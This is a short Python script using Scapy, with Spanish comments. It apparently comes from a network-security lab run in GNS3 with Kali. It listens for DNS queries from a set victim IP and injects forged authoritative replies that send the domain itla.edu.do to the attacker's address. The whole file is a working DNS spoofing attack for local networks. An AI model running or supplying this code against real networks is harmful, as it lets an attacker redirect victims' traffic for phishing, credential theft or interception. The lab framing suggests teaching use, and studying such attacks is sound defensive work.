from scapy.all import *

INTERFAZ = "eth0"                     # Interfaz de tu Kali en GNS3
DOMINIO_OBJETIVO = b"itla.edu.do"     
IP_ATACANTE = "192.168.124.135"       
IP_VICTIMA = "192.168.124.2"          

def procesar_paquete(packet):
    # Verificar que el paquete tenga capa DNS y sea una consulta (QR == 0)
    if packet.haslayer(DNS) and packet[DNS].qr == 0:
        qname = packet[DNSQR].qname
        
        # Validar si el dominio coincide y proviene de la víctima
        if DOMINIO_OBJETIVO in qname and packet[IP].src == IP_VICTIMA:
            print(f"[+] Petición DNS detectada para: {qname.decode()}")
            
            # Construimos el paquete desde la Capa 2 (Ethernet)
            paquete_falso = (
                Ether(dst=packet[Ether].src, src=packet[Ether].dst) /
                IP(dst=packet[IP].src, src=packet[IP].dst) /
                UDP(dport=packet[UDP].sport, sport=packet[UDP].dport) /
                DNS(
                    id=packet[DNS].id,         # Mismo ID de transacción
                    qr=1,                      # 1 = Respuesta
                    aa=1,                      # Autoritativo
                    qd=packet[DNS].qd,         
                    an=DNSRR(                  
                        rrname=qname,
                        type='A',              
                        rclass='IN',
                        ttl=10,                
                        rdata=IP_ATACANTE      # IP de Kali
                    )
                )
            )
            
            # sendp envía el paquete en Capa 2 a través de la interfaz física
            sendp(paquete_falso, iface=INTERFAZ, verbose=False)
            print(f"[!] Respuesta falsa inyectada en la red con éxito.\n")

print(f"[*] Escuchando consultas DNS de la víctima {IP_VICTIMA} en la interfaz {INTERFAZ}...")
filtro_bpf = f"udp port 53 and src host {IP_VICTIMA}"
sniff(iface=INTERFAZ, filter=filtro_bpf, prn=procesar_paquete, store=0)
